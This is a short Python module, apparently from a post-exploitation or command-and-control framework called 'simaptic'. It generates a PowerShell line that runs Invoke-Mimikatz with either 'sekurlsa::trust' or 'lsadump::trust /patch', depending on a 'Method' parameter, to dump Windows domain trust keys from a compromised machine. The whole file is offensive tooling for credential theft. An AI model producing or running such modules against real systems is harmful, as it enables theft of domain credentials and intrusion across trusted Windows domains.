from simaptic.server.core.module_context import ModuleContext
from simaptic.server.core.module_models import ModuleResult


class Module:
    @staticmethod
    def generate(context: ModuleContext) -> ModuleResult:
        params = context.params
        script_end = ""
        if params["Method"].lower() == "sekurlsa":
            script_end += "Invoke-Mimikatz -Command '\"sekurlsa::trust\"'"
        else:
            script_end += "Invoke-Mimikatz -Command '\"lsadump::trust /patch\"'"

        return context.finish(script_end)
